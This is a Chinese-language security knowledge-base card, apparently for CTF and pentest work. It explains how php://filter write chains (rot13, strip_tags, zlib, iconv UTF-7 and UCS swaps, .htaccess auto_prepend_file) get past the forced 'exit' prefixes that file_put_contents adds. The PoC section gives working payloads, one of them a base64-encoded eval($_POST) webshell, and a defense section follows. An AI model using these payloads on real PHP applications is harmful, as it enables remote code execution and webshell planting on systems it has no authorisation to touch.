---
id: web-php-rce-put-contents-exit-prefix-filter-matrix-alternatives
title: file_put_contents 死亡前缀的替代过滤器矩阵：base64 受限时用 rot13、strip_tags 组合、zlib 组合、.htaccess 预包含与 iconv 编码绕过
type: scenario
domain: web
path: web/php/rce
technique: put-contents-exit-prefix-filter-matrix-alternatives
tags:
- php
- file-put-contents
- php-filter
- exit-bypass
- rot13
- strip-tags
- zlib
- htaccess
- iconv
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V989
  verified_at: '2026-11-21T16:37:49+08:00'
  notes: '已对照原文与 9 张截图核对：base64 补位、rot13（图02 落盘 <?cuc rkvg();<?php phpinfo();?>）、strip_tags|base64（图04）、zlib.deflate|tolower|inflate（图05 落盘 @eval 且 phpinfo 可执行）、UCS-2 两位交换（图14 cat 结果）、utf-8.utf-7|base64-decode（图19 URL 与 PD9waHAgQGV2YWwoJF9QT1NUWydhJ10pOz8+ 载荷）、.htaccess write=string.strip_tags 预包含（图06/07 读 flag）与尾随杂糅 \ + 换行 + # 注释（图23）均与卡一致。strip_tags 在 PHP7.3+ 废弃/段错误、rot13 依赖 short_open_tag 关闭的边界与原文一致。dedup 其余为不同 sink/技巧卡，非重复。无受影响版本字段，做 --clear。未在真实环境复测；图 01/02/04/05/06/07/14/19/23 已读，其余 14 张为同类效果图策略性未读。'
url: /docs/web/php/rce/web-php-rce-put-contents-exit-prefix-filter-matrix-alternatives/
draft: false
kb_aliases:
- 死亡代码过滤器矩阵
- file_put_contents 绕过 exit 多种过滤器
- string.rot13 绕过死亡代码
- string.strip_tags 绕过 exit
- zlib.deflate string.tolower zlib.inflate 写 shell
- convert.iconv UCS 绕过死亡代码
- php://filter 选择矩阵
---

## 一句话结论

`file_put_contents` 的写入内容被强制拼接 `<?php exit();`（死亡前缀）或尾随杂糅代码时，除了常见的 `convert.base64-decode` 对齐剥离外，还可按环境限制更换写侧过滤器：`string.rot13`、`string.strip_tags|convert.base64-decode`、`zlib.deflate|string.tolower|zlib.inflate`、`convert.iconv.UCS-2/4` 字节交换、`convert.iconv.utf-8.utf-7`（把 base64 的 `=` 变成 `+AD0-` 规避填充截断），以及写 `.htaccess` 做自动预包含——核心都是让死亡代码在落盘前被「改写/降解/注释掉」，而目标 PHP 代码保持可执行。

## 原理

- **写侧过滤器在落盘前改写整个数据流**：`file_put_contents('php://filter/write=<filters>/resource=<file>', $data)` 中，`$data`（包括应用拼接进来的死亡前缀）先经过过滤器链，再以过滤后的字节写入文件。攻击者不必在 PHP 语法层面对抗 `exit()`，而是控制最终落盘的字节。
- **死亡前缀的三种形态决定过滤器选择**：
  - 双变量可控：`file_put_contents($filename, "<?php exit();".$content)`——filename 可带 `php://filter`，内容可精心构造；
  - 单变量：`file_put_contents($content, "<?php exit();".$content)`（如 ThinkPHP `File::set` 一类组件）——filename 与内容同源，死亡代码无 `?>` 收尾，只能靠过滤器把前缀本身转码/剥离；
  - 尾随杂糅：`file_put_contents($filename, $content."\nxxxxxx")`——重点是让尾随垃圾不破坏 `.htaccess` 等格式（用注释符处理）。
- **base64-decode 为什么常被优先使用**：它丢弃非 Base64 字符，把 `<?php exit();?>` 降解为 `phpexit` 等合法字符后成组解码成垃圾字节，补位对齐后载荷原样解出（详见关联卡）。
- **替代过滤器的原理**：
  - `string.rot13`：写侧把字母做 ROT13。前缀 `<?php exit();` 的字母被转成 `<?cuc rkvg();`，`<?` 与标点保留；当 `short_open_tag=Off` 时该段仅作为 HTML 输出，后面的目标代码正常执行。若开启短标签，残留的 `<?` 会被当作 PHP 起始而报错，因此该法有环境限制。
  - `string.strip_tags`：按 HTML 标签剔除 `<...>` 片段；用它可把死亡前缀连同 `<? ?>` 标签一起去掉，或配合 `?>` 闭合后再剥离，让剩余载荷可解码。该过滤器在 PHP 7.3.0 之后被废弃/会触发段错误，仅适合 PHP 5 环境。
  - `zlib.deflate|string.tolower|zlib.inflate`：先压缩、对压缩流做小写变换、再解压，字节在「压缩—变形—解压」过程中被扰乱，使死亡代码不再成句，而精心构造的目标代码保留；用于 PHP 7 且 strip_tags 不可用的环境（原文报告的方法，具体载荷见 PoC）。
  - `convert.iconv.*`：按字符集转换/字节序交换扰乱前缀。`UCS-2LE.UCS-2BE` 两位一反转、`UCS-4LE.UCS-4BE` 四位一反转，要求载荷长度分别为 2/4 的倍数；`utf-8→utf-7` 会把 `=` 变成 `+AD0-`，从而规避 base64 解码在 `=`（填充符）处截断后续字符的问题。
- **为什么单变量场景要处理 `=`**：单变量拼接后整段都进 base64 解码，Payload 的 `=` 会被当作填充结束，后续字符被忽略导致内容丢失；先用 utf-7 把 `=` 编码掉，或把 `=` 放进会被 `strip_tags` 删除的标签里，即可绕开。
- **`.htaccess` 预包含**：若应用允许写 `.htaccess`，可直接写入 `php_value auto_prepend_file <目标文件>`，让后续请求自动包含目标文件；写入时用 `?>` 闭合死亡代码、用 `string.strip_tags` 去掉 HTML 标签，尾随杂糅则用 `\` 换行 + `#` 注释掉。

## 触发条件

- 存在把用户可控数据写入文件的点，且写入内容被拼接死亡前缀或尾随杂糅代码（典型如 `file_put_contents($filename, "<?php exit();".$content)`、组件 `File::set`、缓存/日志写入）。
- 文件名可控且未禁止 `php://` 协议（可用 `php://filter/write=.../resource=...`）。
- 目标过滤器可用：`convert.base64-decode`、`string.rot13` 默认可用；`string.strip_tags` 仅 PHP<7.3；`zlib.*` 需 zlib 扩展（默认编译）；`convert.iconv.*` 需 iconv 扩展（默认编译）。
- 落盘路径位于 Web 可访问且可解析（或可写 `.htaccess`/`.user.ini` 的目录）。

## 利用步骤

1. 判断拼接形态：抓包/源码确认是「前缀+内容」「单变量」还是「内容+尾随垃圾」，以及 filename 是否可作为 php://filter 使用。
2. 优先尝试 base64-decode 对齐法（见关联卡）；若 base64 过滤器被过滤、或 `=` 导致内容丢失，按环境选择替代过滤器：
   - PHP5：`string.strip_tags|convert.base64-decode` 或 `string.rot13`（short_open_tag 关闭时）；
   - PHP7：`zlib.deflate|string.tolower|zlib.inflate` 组合，或 `convert.iconv.utf-8.utf-7|convert.base64-decode`；
   - 可写 `.htaccess`：`write=string.strip_tags` 写 `auto_prepend_file`。
3. 构造目标 PHP 代码对应的编码形式（rot13、base64、UCS 成对/四字节交换等），必要时补位使长度满足过滤器分组要求。
4. 提交请求写入文件，访问落盘文件/触发预包含验证执行。
5. 若 `.htaccess` 写入格式错误会导致站点 500 且无法再写（未 unlink 时），谨慎测试、先备份或确认可反复覆盖。

## PoC

```text
# 1) rot13（PHP5，short_open_tag=Off）
filename = php://filter/write=string.rot13/resource=s1mple.php
content  = <?cuc cucvasb();?>            # 即 <?php phpinfo();?> 的 rot13

# 2) strip_tags + base64（PHP<7.3）
filename = php://filter/string.strip_tags|convert.base64-decode/resource=s1mple.php
content  = ?>PD9waHAgcGhwaW5mbygpOz8+     # ?> 闭合死亡前缀，base64 为 <?php phpinfo();?>

# 3) zlib 组合（PHP7，原文报告）
filename = php://filter/zlib.deflate|string.tolower|zlib.inflate/resource=s1mple.php
content  = php://filter/zlib.deflate|string.tolower|zlib.inflate|?><?php%0dphpinfo();?>/resource=s1mple.php

# 4) 单变量/等号问题：utf-8 -> utf-7 把 "=" 变成 +AD0- 后再 base64-decode
filename = php://filter/write=PD9waHAgQGV2YWwoJF9QT1NUWydhJ10pOz8+|convert.iconv.utf-8.utf-7|convert.base64-decode/resource=s1mple.php

# 5) UCS-2 两位交换（载荷长度需为偶数）
filename = php://filter/convert.iconv.UCS-2LE.UCS-2BE/resource=s1mple.php

# 6) 写 .htaccess 预包含（strip_tags 去掉标签，?> 闭合死亡前缀）
filename = php://filter/write=string.strip_tags/resource=.htaccess
content  = ?>php_value auto_prepend_file G:\s1mple.php
```

## 变体与关联

- **base64-decode 对齐法**：`web-php-rce-put-contents-exit-prefix-base64-decode-webshell`（`phpexit` 7 位补 1 位对齐）。
- **单变量 sink 的组件链**：ThinkPHP 5.0.x `File::set` 用 `convert.iconv.utf-8.utf-7|convert.base64-decode` 洗掉 `<?php //… exit();?>` 前缀（`web-php-deserialization-thinkphp50-windows-pivot-output-file-set-webshell`），ThinkPHP 6 用 `write=convert.base64-decode`（`web-php-deserialization-thinkphp6-cachestore-file-set-filter-base64-webshell`）。
- **.htaccess 预包含**：`web-php-file-inclusion-htaccess-auto-prepend-base64-filter`、`web-generic-file-upload-htaccess-auto-append-php-filter-base64`。
- **尾随杂糅**：写 `.htaccess` 时用 `\` + 换行 + `#` 把后续垃圾注释掉，保证配置可解析；无 unlink 时可反复覆盖写入。
- **边界**：`string.strip_tags` 在 PHP 7.3+ 不可用/段错误；rot13 依赖 short_open_tag 关闭；iconv/zlib 需对应扩展；不应在未授权环境测试。

## 检测与防御

- 禁止把用户输入直接作为 `file_put_contents`/`fopen` 的文件名，对 `php://`、`data://` 等封装协议做白名单/禁用（`allow_url_include=Off`、禁用不必要封装）。
- 写入内容若必须可被解析，追加 `exit` 类防护并不能替代参数化与路径限制；应使用固定路径、随机名和服务端可控内容。
- 禁用不需要的过滤器/扩展（iconv、zlib、rot13 在业务无用时可限制），及时升级 PHP 并避免使用已废弃 `string.strip_tags`。
- 监控 Web 目录中新出现的 `.htaccess`/`.user.ini` 与含 `php://filter` 字符串的写入请求。
